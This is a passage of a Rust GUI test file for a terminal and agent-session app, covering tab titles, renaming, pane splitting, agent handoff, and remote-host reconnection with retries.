            Some(krill_proto::control::Request::Close {
                session: krill_proto::SessionId(77)
            })
        ),
        "{closed:?}"
    );
}

/// Orca 정합(탭 바): 활성 탭의 닫기 버튼만 항상 보이고 비활성은 호버 전 숨는다.
/// 타이틀바 높이는 Orca `h-[36px]` 그대로다.
#[gpui::test]
fn tab_close_visible_only_on_selected_and_titlebar_height(cx: &mut TestAppContext) {
    let (view, cx) = open(cx, state_path("tab-close"));
    cx.simulate_keystrokes("cmd-t cmd-t");
    cx.run_until_parked();
    assert_eq!(layout_of(&view, cx).active(), 2);
    assert!(
        cx.debug_bounds("close-tab-2").is_some(),
        "selected tab must always show its close button"
    );
    assert!(
        cx.debug_bounds("close-tab-0").is_none(),
        "unselected tab must hide its close button before hover"
    );
    assert!(
        cx.debug_bounds("close-tab-1").is_none(),
        "unselected tab must hide its close button before hover"
    );
    let bar = cx.debug_bounds("titlebar").expect("titlebar");
    assert!(
        (f32::from(bar.size.height) - 36.).abs() < 0.5,
        "titlebar height must stay Orca h-[36px], got {bar:?}"
    );
}

/// OWE-633: 팝아웃 핸드오프 클릭은 새 에이전트 탭을 띄우고 클립보드에 브리프를 전달한다.
/// 브리프 입력은 에이전트가 준비될 때까지 기다렸다가 보내므로, 시작 직후 알림은 대기 문구다.
#[gpui::test]
fn handoff_spawns_agent_tab_and_waits_for_ready(cx: &mut TestAppContext) {
    let (view, cx) = open(cx, state_path("handoff"));
    let brief = "[KRILL SESSION HANDOFF]\nSource session: s9\nTarget agent: codex\n".to_owned();
    let tabs_before = layout_of(&view, cx).tabs().len();
    view.update(cx, |this, cx| {
        this.spawn_handoff_agent("codex", brief.clone(), cx);
    });
    view.update(cx, |this, _| {
        assert_eq!(this.layout.tabs().len(), tabs_before + 1);
        let pane = this.layout.active_tab().focused;
        assert_eq!(
            this.launch_for(pane).program,
            Program::Agent { id: "codex".into() }
        );
        // 아직 붙지 않은 새 탭이라 세션은 없다.
        assert_eq!(this.layout.session(pane), None);
        assert_eq!(
            this.notice,
            Some(
                krill_app_core::i18n::catalog::popout::HANDOFF_WAITING
                    .format(&[("agent", "codex")])
            )
        );
    });
    let clip = cx.read_from_clipboard().and_then(|c| c.text());
    assert_eq!(clip.as_deref(), Some(brief.as_str()));
}

/// OWE-633 추가 과제: 세션이 붙지 않으면 시간 초과 오류를 알리고 브리프를 치지 않는다.
#[gpui::test]
fn handoff_delivery_times_out_without_session(cx: &mut TestAppContext) {
    let (view, cx) = open(cx, state_path("handoff-timeout"));
    view.update(cx, |this, cx| {
        this.new_agent("codex".into(), cx);
        let pane = this.layout.active_tab().focused;
        this.start_handoff_delivery(pane, "codex".into(), b"brief".to_vec(), Duration::ZERO, cx);
    });
    for _ in 0..50 {
        cx.run_until_parked();
        let done = view.update(cx, |this, _| {
            this.notice.clone()
                == Some(
                    krill_app_core::i18n::catalog::popout::HANDOFF_ERR_TIMEOUT
                        .format(&[("agent", "codex")]),
                )
        });
        if done {
            break;
        }
        std::thread::sleep(Duration::from_millis(20));
    }
    view.update(cx, |this, _| {
        assert_eq!(
            this.notice,
            Some(
                krill_app_core::i18n::catalog::popout::HANDOFF_ERR_TIMEOUT
                    .format(&[("agent", "codex")])
            )
        );
    });
}

/// OWE-653: 탭 제목은 사이드바 세션 이름과 같은 규칙(터미널 제목 → 에이전트 → 폴더)을 쓰고,
/// 같은 이름은 번호로 구분하며, 탭마다 상태 점이 붙는다.
#[gpui::test]
fn tab_titles_share_sidebar_rule_and_number_duplicates(cx: &mut TestAppContext) {
    use krill_proto::SessionId;
    use krill_proto::control::{AgentState, AgentStatus, Create};
    use std::sync::Arc;

    struct Memory(sidebar::Snapshot);
    impl sidebar::Source for Memory {
        fn fetch(&self) -> std::io::Result<sidebar::Snapshot> {
            Ok(self.0.clone())
        }
    }
    let session = |id, agent: &str| sidebar::Session {
        id: SessionId(id),
        status: AgentStatus {
            state: AgentState::Working,
            agent: agent.into(),
            ..AgentStatus::UNKNOWN
        },
        worktree: None,
        cwd: Some("/Users/alice/project".into()),
        account: None,
    };
    let sessions = vec![session(1, ""), session(2, ""), session(3, "claude")];
    let snapshot = sidebar::Snapshot {
        sessions: sessions.clone(),
        trees: std::collections::BTreeMap::default(),
    };
    let (view, cx) = open(cx, state_path("tab-titles"));
    cx.simulate_keystrokes("cmd-t cmd-t cmd-t");
    cx.run_until_parked();
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            let panes: Vec<_> = s.layout.tabs().iter().map(|t| t.focused).collect();
            // 제목·상태 점을 함께 비교할 탭들은 같은 워크스페이스에 둔다.
            for pane in &panes {
                s.layout.set_launch(
                    *pane,
                    Create {
                        account: None,
                        program: Program::Login,
                        cwd: b"/Users/alice/project".to_vec(),
                        cols: 80,
                        rows: 24,
                    },
                );
            }
            for (pane, id) in panes.iter().skip(1).zip(1..=3) {
                s.layout.set_session(*pane, SessionId(id));
            }
            s.titles.insert(panes[3], "빌드 중".into());
            let sidebar = s.sidebar.clone();
            sidebar.update(cx, |b, cx| b.connect_source(Arc::new(Memory(snapshot)), cx));
        });
    });
    cx.run_until_parked();
    view.update(cx, |s, cx| {
        s.sidebar.update(cx, |sidebar, cx| {
            sidebar.set_title(SessionId(3), "빌드 중", cx);
        });
    });
    let labels = cx.update(|_, cx| {
        let s = view.read(cx);
        assert_eq!(s.workspace_tabs(cx), vec![0, 1, 2, 3]);
        s.layout
            .tabs()
            .iter()
            .map(|t| s.pane_label(t.focused, cx))
            .collect::<Vec<_>>()
    });
    // 세션 없는 첫 탭은 "터미널", 세션 1·2는 사이드바처럼 폴더 이름, 3은 에이전트, 제목이 있으면 제목.
    assert_eq!(
        labels[0],
        krill_app_core::i18n::catalog::shell::NEW_TERMINAL.get()
    );
    assert_eq!(labels[1], sidebar::session_label(&sessions[0], None).0);
    assert_eq!(labels[1], "project");
    assert_eq!(labels[2], "project");
    assert_eq!(labels[3], "빌드 중");
    let mut numbered = labels.clone();
    super::tabs::number_duplicates(&mut numbered);
    assert_eq!(
        numbered[1..3],
        ["project".to_owned(), "project 2".to_owned()]
    );
    for id in ["tab-state-0", "tab-state-1", "tab-state-2", "tab-state-3"] {
        assert!(
            cx.debug_bounds(id).is_some(),
            "{id}: tab must show its state dot"
        );
    }
}

#[gpui::test]
fn daemon_title_change_replaces_hidden_tab_screen_cache(cx: &mut TestAppContext) {
    use krill_proto::control::AgentStatus;
    struct Memory(sidebar::Snapshot);
    impl sidebar::Source for Memory {
        fn fetch(&self) -> std::io::Result<sidebar::Snapshot> {
            Ok(self.0.clone())
        }
    }
    let (view, cx) = open(cx, state_path("tab-title-refresh"));
    let snapshot = |title: &str| sidebar::Snapshot {
        sessions: vec![sidebar::Session {
            id: SessionId(51),
            status: AgentStatus {
                title: Some(title.into()),
                ..AgentStatus::UNKNOWN
            },
            worktree: None,
            cwd: Some("/repo".into()),
            account: None,
        }],
        ..Default::default()
    };
    let pane = view.update(cx, |s, cx| {
        let pane = s.layout.active_tab().focused;
        s.layout.set_session(pane, SessionId(51));
        s.sidebar.update(cx, |sb, cx| {
            sb.connect_source(Arc::new(Memory(snapshot("First task"))), cx);
        });
        pane
    });
    cx.run_until_parked();
    view.update(cx, |s, cx| {
        s.titles.insert(pane, "First screen title".into());
        s.sidebar.update(cx, |sb, cx| {
            sb.set_title(SessionId(51), "First screen title", cx);
        });
        assert_eq!(s.pane_label(pane, cx), "First screen title");
        s.sidebar.update(cx, |sb, cx| {
            sb.connect_source(Arc::new(Memory(snapshot("Second task"))), cx);
        });
    });
    cx.run_until_parked();
    view.update(cx, |s, cx| {
        assert_eq!(
            s.titles[&pane], "First screen title",
            "hidden pane has no new frames"
        );
        assert_eq!(s.pane_label(pane, cx), "Second task");
        s.layout.set_tab_title(s.layout.active(), Some("My title"));
        assert_eq!(s.tab_display_label(s.layout.active(), cx), "My title");
    });
}

/// OSC 제목이 없는 agy 탭도 데몬의 대화 제목·첫 프롬프트 제목을 표시한다.
#[gpui::test]
fn agy_tab_titles_use_sidebar_titles_without_osc(cx: &mut TestAppContext) {
    use krill_proto::control::AgentStatus;
    use std::sync::Arc;

    struct Memory(sidebar::Snapshot);
    impl sidebar::Source for Memory {
        fn fetch(&self) -> std::io::Result<sidebar::Snapshot> {
            Ok(self.0.clone())
        }
    }
    let sessions = vec![
        sidebar::Session {
            id: SessionId(81),
            status: AgentStatus {
                agent: "agy".into(),
                title: Some("상단 탭 제목 수정".into()),
                ..AgentStatus::UNKNOWN
            },
            worktree: None,
            cwd: Some("/repo".into()),
            account: None,
        },
        sidebar::Session {
            id: SessionId(82),
            status: AgentStatus {
                agent: "agy".into(),
                ..AgentStatus::UNKNOWN
            },
            worktree: None,
            cwd: Some("/repo".into()),
            account: None,
        },
    ];
    let (view, cx) = open(cx, state_path("agy-tab-titles"));
    cx.simulate_keystrokes("cmd-t");
    view.update(cx, |s, cx| {
        for (tab, session) in s.layout.tabs().to_vec().iter().zip(&sessions) {
            s.layout.set_session(tab.focused, session.id);
            // 화면 프레임이 OSC 없이 도착하면 빈 제목이 캐시에 들어간다.
            s.titles.insert(tab.focused, String::new());
        }
        s.sidebar.update(cx, |sb, cx| {
            sb.connect_source(
                Arc::new(Memory(sidebar::Snapshot {
                    sessions: sessions.clone(),
                    trees: BTreeMap::new(),
                })),
                cx,
            );
        });
    });
    cx.run_until_parked();
    view.update(cx, |s, cx| {
        s.sidebar.update(cx, |sb, cx| {
            sb.set_auto_title(SessionId(82), "첫 요청에서 만든 제목", cx);
        });
        for (tab, expected) in s
            .layout
            .tabs()
            .iter()
            .zip(["상단 탭 제목 수정", "첫 요청에서 만든 제목"])
        {
            assert_eq!(s.pane_label(tab.focused, cx), expected);
        }
        let pane = s.layout.tabs()[1].focused;
        // A nonempty default OSC title must yield to the same prompt title as
        // the sidebar, rather than freezing the tab at "Claude Code".
        for raw in [
            "Claude Code",
            "✳ Claude Code",
            "worktree-1",
            r"관리자: C:\Windows\system32\WindowsPowerShell\v1.0\powershell.exe",
            "Windows PowerShell",
            "Administrator: pwsh",
            "cmd",
        ] {
            s.titles.insert(pane, raw.into());
            s.sidebar.update(cx, |sb, cx| {
                sb.set_title(SessionId(82), raw, cx);
            });
            assert_eq!(s.pane_label(pane, cx), "첫 요청에서 만든 제목", "{raw}");
        }
        s.titles.insert(pane, "⠂ 실제 터미널 제목".into());
        s.sidebar.update(cx, |sb, cx| {
            sb.set_title(SessionId(82), "⠂ 실제 터미널 제목", cx);
        });
        assert_eq!(s.pane_label(pane, cx), "실제 터미널 제목");
        s.titles.insert(pane, "작업 powershell.exe review".into());
        s.sidebar.update(cx, |sb, cx| {
            sb.set_title(SessionId(82), "작업 powershell.exe review", cx);
        });
        assert_eq!(s.pane_label(pane, cx), "작업 powershell.exe review");
        s.layout.set_tab_title(1, Some("사용자가 지정한 제목"));
        assert_eq!(s.tab_display_label(1, cx), "사용자가 지정한 제목");
    });
}

/// OWE-870: 사용자 지정 탭 제목은 자동 제목을 덮어쓰고 `layout.bin`에 영속된다.
/// 비우면 자동 제목으로 복귀한다.
#[gpui::test]
fn custom_tab_title_overrides_label_and_persists(cx: &mut TestAppContext) {
    let path = state_path("tab-rename");
    let (view, cx) = open(cx, path.clone());
    cx.simulate_keystrokes("cmd-t");
    cx.run_until_parked();
    view.update(cx, |s, cx| {
        s.change(true, cx, |l| l.set_tab_title(1, Some("  배포 탭  ")));
    });
    cx.run_until_parked();
    let label = cx.update(|_, cx| view.read(cx).tab_display_label(1, cx));
    assert_eq!(label, "배포 탭");
    let saved = layout_of(&view, cx);
    assert_eq!(saved.tab_title(1), Some("배포 탭"));
    assert_eq!(Layout::load(&path).unwrap(), saved);
    // 비우면 자동 제목으로 복귀한다.
    view.update(cx, |s, cx| {
        s.change(true, cx, |l| l.set_tab_title(1, Some("   ")));
    });
    cx.run_until_parked();
    let (label, auto) = cx.update(|_, cx| {
        let s = view.read(cx);
        (
            s.tab_display_label(1, cx),
            s.pane_label(s.layout.tabs()[1].focused, cx),
        )
    });
    assert_eq!(label, auto);
}

/// 인라인 이름은 Enter·blur로 저장하고, 빈 값은 자동 제목으로 복귀한다.
#[gpui::test]
fn tab_rename_inline_saves_clears_and_cancels(cx: &mut TestAppContext) {
    let (view, cx) = open(cx, state_path("tab-rename-inline"));
    cx.update(|window, _| window.activate_window());
    cx.run_until_parked();
    cx.simulate_keystrokes("cmd-r");
    cx.run_until_parked();
    assert!(cx.debug_bounds("tab-rename-input").is_some());
    assert!(cx.debug_bounds("tab-rename-dialog").is_none());
    cx.update(|window, cx| {
        view.update(cx, |s, cx| {
            s.tab_rename
                .as_ref()
                .unwrap()
                .input
                .update(cx, |input, cx| {
                    input.set_value("  배포 탭  ", window, cx);
                });
        });
    });
    cx.simulate_keystrokes("enter");
    cx.run_until_parked();
    assert_eq!(layout_of(&view, cx).tab_title(0), Some("배포 탭"));
    assert!(cx.debug_bounds("tab-rename-input").is_none());
    cx.simulate_keystrokes("cmd-r");
    cx.run_until_parked();
    cx.update(|window, cx| {
        view.update(cx, |s, cx| {
            s.tab_rename
                .as_ref()
                .unwrap()
                .input
                .update(cx, |input, cx| input.set_value("취소", window, cx));
        });
    });
    cx.simulate_keystrokes("escape");
    cx.run_until_parked();
    view.read_with(cx, |s, _| {
        assert!(
            s.tab_rename.is_none(),
            "Escape inside tab-rename-input must cancel inline rename (R2A-12)"
        );
    });
    assert_eq!(layout_of(&view, cx).tab_title(0), Some("배포 탭"));
    // Clicking away / blurring after Escape must not save the cancelled text.
    cx.update(|window, cx| {
        view.update(cx, |s, cx| {
            assert!(
                s.focus.is_focused(window),
                "Escape must return focus to Shell workspace"
            );
            s.focus.focus(window, cx);
        });
    });
    cx.run_until_parked();
    assert_eq!(layout_of(&view, cx).tab_title(0), Some("배포 탭"));
    cx.simulate_keystrokes("cmd-r");
    cx.run_until_parked();
    cx.update(|window, cx| {
        view.update(cx, |s, cx| {
            s.tab_rename
                .as_ref()
                .unwrap()
                .input
                .update(cx, |input, cx| input.set_value("", window, cx));
            assert!(
                s.tab_rename
                    .as_ref()
                    .unwrap()
                    .input
                    .read(cx)
                    .focus_handle(cx)
                    .is_focused(window),
                "inline input must retain focus"
            );
            s.focus.focus(window, cx);
        });
    });
    cx.run_until_parked();
    assert_eq!(layout_of(&view, cx).tab_title(0), None);
}

/// OWE-854: 사이드바 세션 행 '이름 변경'은 그 세션 탭을 열고 탭 이름 변경 대화상자를 띄우며,
/// 저장한 탭 사용자 제목이 사이드바 세션 행 라벨에 우선 반영되고 지우면 기존 라벨로 돌아간다.
#[gpui::test]
fn sidebar_rename_session_opens_tab_rename(cx: &mut TestAppContext) {
    let (view, cx) = open(cx, state_path("sidebar-rename-session"));
    cx.run_until_parked();
    let sess = sidebar::Session {
        id: krill_proto::SessionId(77),
        status: krill_proto::control::AgentStatus {
            agent: "claude".into(),
            ..krill_proto::control::AgentStatus::UNKNOWN
        },
        worktree: Some("/repo/wt".into()),
        cwd: Some("/repo/wt".into()),
        account: None,
    };
    view.update(cx, |this, cx| {
        this.sidebar.update(cx, |sb, cx| {
            sb.set_title(krill_proto::SessionId(77), "터미널 기본 제목", cx);
            assert_eq!(sb.session_label(&sess).0, "터미널 기본 제목");
            cx.emit(sidebar::RenameSession(krill_proto::SessionId(77)));
        });
    });
    cx.run_until_parked();
    cx.update(|window, cx| {
        view.update(cx, |s, cx| {
            assert_eq!(
                s.layout.session(s.layout.active_tab().focused),
                Some(krill_proto::SessionId(77))
            );
            assert_eq!(s.tab_rename.as_ref().map(|r| r.pane), s.layout.focused());
            let rename = s.tab_rename.as_ref().expect("rename open");
            rename.input.update(cx, |input, cx| {
                input.set_value("  사용자 지정 세션  ", window, cx);
            });
            s.finish_tab_rename(true, cx);
        });
    });
    cx.run_until_parked();
    view.read_with(cx, |s, cx| {
        assert_eq!(
            s.sidebar.read(cx).session_label(&sess).0,
            "사용자 지정 세션"
        );
    });
    // 제목을 비우면 기존 라벨로 복귀한다.
    cx.update(|window, cx| {
        view.update(cx, |s, cx| {
            let active = s.layout.active();
            s.begin_tab_rename(active, window, cx);
            s.tab_rename
                .as_ref()
                .unwrap()
                .input
                .update(cx, |input, cx| input.set_value("", window, cx));
            s.finish_tab_rename(true, cx);
        });
    });
    cx.run_until_parked();
    view.read_with(cx, |s, cx| {
        assert_eq!(
            s.sidebar.read(cx).session_label(&sess).0,
            "터미널 기본 제목"
        );
    });
}

/// OWE-870: 왼쪽 탭 닫기는 기준 탭 왼쪽의 비고정 탭만 닫고 닫은 세션을 기록한다(⌘⇧T 복원용).
#[gpui::test]
fn close_tabs_to_left_keeps_pinned_and_records(cx: &mut TestAppContext) {
    let (view, cx) = open(cx, state_path("tab-close-left"));
    cx.simulate_keystrokes("cmd-t cmd-t cmd-t");
    cx.run_until_parked();
    view.update(cx, |s, cx| {
        s.change(true, cx, |l| {
            l.toggle_pin_tab(1);
            l.activate(2);
        });
    });
    cx.run_until_parked();
    view.update(cx, |s, cx| s.close_tabs_to_left(2, cx));
    cx.run_until_parked();
    let l = layout_of(&view, cx);
    assert_eq!(l.tabs().len(), 3);
    assert!(l.is_tab_pinned(0));
    assert_eq!(l.active(), 1);
}

/// OWE-653: 단일 칸에서도 활성 패인 우상단의 분할 버튼은 보이고(호버 시 상하 분할·닫기 노출),
/// 오른쪽 패널 토글·저장 명령·맥락 복사는 탭 바 안의 아이콘으로 남는다.
#[gpui::test]
fn single_pane_hides_header_and_commands_live_in_titlebar(cx: &mut TestAppContext) {
    let (view, cx) = open(cx, state_path("pane-header"));
    assert_eq!(layout_of(&view, cx).active_tab().focused.get(), 0);
    let header = "pane-header-0";
    cx.run_until_parked();
    assert!(
        cx.debug_bounds(header).is_some(),
        "single focused pane mounts chromeless split header"
    );
    assert!(
        cx.debug_bounds("pane-split-right-0").is_some(),
        "single focused pane shows split-right button inside the pane"
    );
    assert!(
        cx.debug_bounds("pane-split-down-0").is_none(),
        "split-down button stays hidden until hovered"
    );
    assert!(
        cx.debug_bounds("pane-close-0").is_none(),
        "single pane shows no close button"
    );
    assert!(
        cx.debug_bounds("split-right").is_none(),
        "titlebar must not carry a split-right button"
    );
    let bar = cx.debug_bounds("titlebar").expect("titlebar");
    for id in ["toggle-panel", "titlebar-more", "new-tab"] {
        let b = cx.debug_bounds(id).expect("command button stays reachable");
        assert!(
            bar.contains(&b.center()),
            "{id} must sit inside the tab bar, got {b:?} vs {bar:?}"
        );
    }
    let split_btn = cx
        .debug_bounds("pane-split-right-0")
        .expect("pane split-right button");
    cx.simulate_click(split_btn.center(), Modifiers::default());
    cx.run_until_parked();
    assert_eq!(layout_of(&view, cx).visible().len(), 2);
    assert!(
        cx.debug_bounds("pane-split-right-1").is_some(),
        "newly focused split pane shows its split-right button"
    );
    assert!(
        cx.debug_bounds("pane-split-right-0").is_none(),
        "unfocused split pane hides split-right until hovered"
    );
    let header_bounds = cx.debug_bounds(header).expect("split panes mount header");
    assert!(
        cx.debug_bounds("pane-close-0").is_none(),
        "floating pane header auto-hides close button until hovered"
    );
    cx.simulate_mouse_move(header_bounds.center(), None, Modifiers::default());
    cx.run_until_parked();
    assert!(
        cx.debug_bounds("pane-close-0").is_some(),
        "hovering floating pane header reveals controls"
    );
    assert!(
        cx.debug_bounds("pane-split-right-0").is_some(),
        "hovering floating pane header reveals split-right"
    );
    assert!(
        cx.debug_bounds("pane-split-down-0").is_some(),
        "hovering floating pane header reveals split-down"
    );
    cx.simulate_mouse_move(point(px(120.), px(240.)), None, Modifiers::default());
    cx.run_until_parked();
    assert!(
        cx.debug_bounds("pane-close-0").is_none(),
        "leaving floating pane header hides controls again"
    );
}

/// OWE-653: 콜드 복원 배너의 버튼은 문구 오른쪽 끝에 정렬된다.
#[gpui::test]
fn cold_banner_aligns_buttons_to_the_right(cx: &mut TestAppContext) {
    let (view, cx) = open(cx, state_path("ended-banner"));
    let pane = layout_of(&view, cx).active_tab().focused;
    let (ours, _theirs) = UnixStream::pair().unwrap();
    view.update(cx, |s, cx| {
        s.layout.set_session(pane, krill_proto::SessionId(84));
        s.attach_test(pane, krill_proto::SessionId(84), ours, cx);
        s.cold(
            pane,
            SessionId(84),
            krill_proto::control::Cold {
                screen: Vec::new(),
                history: Vec::new(),
            },
            cx,
        );
    });
    cx.run_until_parked();
    let banner = cx.debug_bounds("session-ended").expect("banner");
    let close = cx.debug_bounds("close-ended-pane").expect("close");
    let restart = cx.debug_bounds("restart-0").expect("restart");
    let right = f32::from(banner.right());
    assert!(
        right - f32::from(close.right()) < 16.,
        "close button hugs the banner's right edge: {close:?} in {banner:?}"
    );
    assert!(restart.left() < close.left());
    assert!(
        f32::from(restart.left()) > f32::from(banner.left()) + f32::from(banner.size.width) / 2.
    );
}

/// 셸·에이전트 모두 종료되면 같은 세션의 분할도 닫고 다른 세션의 포커스는 유지한다.
#[gpui::test]
fn closed_session_removes_mirrors_and_preserves_other_sessions(cx: &mut TestAppContext) {
    let (view, cx) = open(cx, state_path("closed-session-mirrors"));
    for agent in [false, true] {
        let (ours, _theirs) = UnixStream::pair().unwrap();
        view.update(cx, |s, cx| {
            let pane = s.layout.active_tab().focused;
            let session = SessionId(if agent { 91 } else { 90 });
            s.layout.set_session(pane, session);
            s.attach_test(pane, session, ours, cx);
            if agent {
                s.live.get_mut(&pane).unwrap().launch = Some(AgentLaunch {
                    profile: "codex".into(),
                    permission: krill_proto::agent::Permission::Manual,
                });
            }
            s.change(true, cx, |layout| {
                layout.split(Axis::Horizontal);
                let mirror = layout.active_tab().focused;
                layout.set_session(mirror, session);
                layout.split(Axis::Vertical);
            });
            let other = s.layout.active_tab().focused;
            let other_session = SessionId(session.0 + 100);
            let (other_socket, _other_peer) = UnixStream::pair().unwrap();
            s.layout.set_session(other, other_session);
            s.attach_test(other, other_session, other_socket, cx);
            assert!(!s.on_frame(pane, krill_proto::screen::kind::CLOSED, &[0], cx));
            assert_eq!(s.layout.focused(), Some(other));
            assert_eq!(s.layout.session(other), Some(other_session));
            assert!(!s.live[&other].pane.is_closed());
            assert!(!s.layout.sessions().contains(&session));
            assert_eq!(s.layout.tabs().len(), 1);
        });
        cx.run_until_parked();
        assert!(cx.debug_bounds("session-ended").is_none());
    }
}

#[test]
fn known_start_failures_get_next_steps() {
    use krill_proto::control::Failure;
    let no_holder = std::io::Error::other(Failure::NoHolder.to_string());
    assert_eq!(start_error_text(&no_holder), text::START_NO_HOLDER.get());
    let unknown = std::io::Error::new(
        std::io::ErrorKind::InvalidInput,
        Failure::UnknownAgent.to_string(),
    );
    assert_eq!(start_error_text(&unknown), text::START_UNKNOWN_AGENT.get());
    let other = std::io::Error::other("disk full");
    assert_eq!(start_error_text(&other), "disk full");
}

/// MK-131(OWE-667): 새 세션 메뉴의 실행 위치(내 Mac 기본값 + 연결된 원격 호스트) 선택과
/// 원격 세션 패인의 탭·패인 헤더 호스트 배지 표시, 분할 시 호스트 상속을 검증한다.
#[gpui::test]
fn multi_host_shell_execution_locations_host_badges_and_sidebar_grouping(cx: &mut TestAppContext) {
    use krill_app_core::hosts::{HostId, HostStatus, RemoteHostSpec};

    let (view, cx) = open(cx, state_path("multi-host-shell"));
    cx.update(|_, cx| krill_app_core::settings::init_at(None, cx));
    cx.simulate_resize(gpui::size(px(1200.), px(800.)));
    cx.run_until_parked();
    for lang in [
        krill_app_core::i18n::Language::Ko,
        krill_app_core::i18n::Language::En,
    ] {
        cx.update(|window, cx| {
            krill_app_core::settings::set_language(lang, cx);
            window.draw(cx).clear(cx);
        });
        cx.run_until_parked();
        assert!(
            cx.debug_bounds("sidebar-add-mac").is_none(),
            "Mac pairing lives in the Remote Krill settings page ({lang:?})"
        );
    }
    cx.update(|window, cx| {
        krill_app_core::settings::set_language(krill_app_core::i18n::Language::Ko, cx);
        window.draw(cx).clear(cx);
    });
    cx.run_until_parked();
    let local_pane = layout_of(&view, cx).active_tab().focused;
    assert_eq!(local_pane.get(), 0);
    assert_eq!(layout_of(&view, cx).host(local_pane), &HostId::Local);

    let studio_id = HostId::Remote("studio-mac".into());
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            s.host_manager.sync_specs(&[RemoteHostSpec {
                id: "studio-mac".into(),
                label: "Mac Studio".into(),
                address: "owen@studio.local".into(),
                port: None,
                identity_file: None,
                remote_socket: None,
            }]);
            let manager = s.host_manager.clone();
            s.sidebar.update(cx, move |sb, cx| {
                sb.sync_remote_hosts(&manager, cx);
            });
        });
    });
    cx.run_until_parked();
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            s.sidebar.update(cx, |sidebar, cx| {
                sidebar.set_remote_host_status("studio-mac", HostStatus::Connected, cx);
            });
            assert_eq!(
                s.execution_locations(cx),
                vec![
                    (
                        HostId::Local,
                        text::HOST_LOCAL
                            .mac_or(krill_app_core::i18n::catalog::other_os::HOST_LOCAL)
                            .get()
                            .to_owned()
                    ),
                    (studio_id.clone(), "Mac Studio".to_owned()),
                ]
            );
            // 실행 위치를 원격 호스트로 선택하고 새 탭을 열면 원격 호스트 패인이 생성된다.
            s.set_launch_host(studio_id.clone(), cx);
            s.new_tab_on_launch_host(cx);
        });
    });
    cx.run_until_parked();

    let remote_pane = layout_of(&view, cx).active_tab().focused;
    assert_ne!(remote_pane, local_pane);
    assert_eq!(layout_of(&view, cx).host(remote_pane), &studio_id);
    cx.update(|_, cx| {
        let s = view.read(cx);
        assert_eq!(s.host_name_for_pane(local_pane, cx), None);
        assert_eq!(
            s.host_name_for_pane(remote_pane, cx),
            Some("Mac Studio".to_owned())
        );
    });

    // 로컬 프로젝트는 호스트 섹션으로 감싸지 않는다. 프로젝트 없이 연결만 된 원격 호스트도
    // 프로젝트 목록에 줄을 만들지 않는다(실행 위치 선택·설정에서 다룬다).
    cx.run_until_parked();
    assert!(cx.debug_bounds("host-header-local").is_none());
    assert!(cx.debug_bounds("host-header-studio-mac").is_none());

    // 상단 탭에는 로컬·원격 모두 호스트 배지를 표시하지 않고, 원격 패인 헤더에만 표시한다.
    assert_eq!(local_pane.get(), 0);
    assert_eq!(remote_pane.get(), 1);
    assert!(
        cx.debug_bounds("tab-host-badge-0").is_none(),
        "local tab must not show host badge"
    );
    assert!(
        cx.debug_bounds("tab-host-badge-1").is_none(),
        "remote tab must not show host badge in top tab bar"
    );
    assert!(
        cx.debug_bounds("pane-host-badge-1").is_none(),
        "remote pane header auto-hides before hover"
    );
    let remote_header = cx
        .debug_bounds("pane-header-1")
        .expect("remote pane mounts floating header");
    cx.simulate_mouse_move(remote_header.center(), None, Modifiers::default());
    cx.run_until_parked();
    let badge_bounds = cx
        .debug_bounds("pane-host-badge-1")
        .expect("remote pane header shows host badge on hover");
    assert!(
        (badge_bounds.left() - remote_header.left()) <= px(8.),
        "floating pane header must tightly wrap host badge without left gap: header={remote_header:?}, badge={badge_bounds:?}"
    );

    // 원격 패인을 분할(⌘D)하면 새로 생긴 패인도 같은 원격 호스트를 이어받는다.
    cx.simulate_keystrokes("cmd-d");
    cx.run_until_parked();
    let split_pane = layout_of(&view, cx).active_tab().focused;
    assert_ne!(split_pane, remote_pane);
    assert_eq!(layout_of(&view, cx).host(split_pane), &studio_id);
}

/// 원격 연결 실패 시 실제 Shell IO 태스크가 자동 재시도하며 기존 세션 연결을 유지한다.
/// 연결 훅은 메모리 오류만 반환하므로 gpui 실행기에서 외부 IO를 기다리지 않는다.
#[gpui::test]
fn multi_host_shell_automatically_retries_remote_failure(cx: &mut TestAppContext) {
    use krill_app_core::hosts::{HostTarget, RemoteConnector};
    use std::sync::atomic::{AtomicUsize, Ordering};

    let (view, cx) = open(cx, state_path("remote-retry"));
    let pane = layout_of(&view, cx).active_tab().focused;
    let session = krill_proto::SessionId(73);
    let attempts = Arc::new(AtomicUsize::new(0));
    let count = attempts.clone();
    let target = HostTarget::remote_with_connector(
        "studio",
        PathBuf::new(),
        RemoteConnector::new(
            move || {
                count.fetch_add(1, Ordering::SeqCst);
                Err(std::io::Error::new(
                    std::io::ErrorKind::ConnectionRefused,
                    "remote unavailable",
                ))
            },
            |_, _| {},
        ),
    );
    view.update(cx, |s, cx| {
        s.layout
            .set_host(pane, krill_app_core::hosts::HostId::Remote("studio".into()));
        s.layout.set_session(pane, session);
        s.live
            .insert(pane, Live::new(Shell::spawn_pane(pane, target, None, cx)));
    });
    cx.run_until_parked();
    assert_eq!(attempts.load(Ordering::SeqCst), 1);
    cx.executor().advance_clock(Duration::from_millis(200));
    cx.run_until_parked();
    assert_eq!(attempts.load(Ordering::SeqCst), 2);
    cx.executor().advance_clock(Duration::from_millis(400));
    cx.run_until_parked();
    assert_eq!(attempts.load(Ordering::SeqCst), 3);
    assert_eq!(layout_of(&view, cx).session(pane), Some(session));
    view.update(cx, |s, _| {
        assert!(!s.live[&pane].pane.is_cold());
        assert_eq!(s.live[&pane].error.as_deref(), Some("remote unavailable"));
    });
}

/// MK-131(OWE-667) 검증 (a):
/// 추가 `krilld` 인스턴스 1개를 임시 상태 디렉터리로 띄우고 가짜 포워더(`KRILL_SSH_BIN` / `krill __forward`)로
/// 원격 호스트를 흉내 내는 통합 테스트:
/// 1. 내 Mac과 원격 호스트 양쪽 세션이 한 사이드바의 각 호스트 그룹 아래 동시에 표시된다.
/// 2. 원격 `krilld`를 `kill -9` 해도 내 Mac 세션과 앱은 영향받지 않고,
///    원격 `krilld` 재기동 시 영속 터널 위에서 자동 재연결·재동기화된다.
#[test]
fn multi_host_local_and_remote_krilld_survive_remote_kill_and_auto_reconnect() {
    use std::fs;
    use std::os::unix::fs::PermissionsExt as _;
    use std::path::Path;
    use std::process::{Child, Command, Stdio};
    use std::sync::mpsc;
    use std::thread;

    use krill_app_core::hosts::{HostId, HostManager, HostStatus, HostTarget, RemoteHostSpec};
    use krill_app_core::pane::{self, Pane};
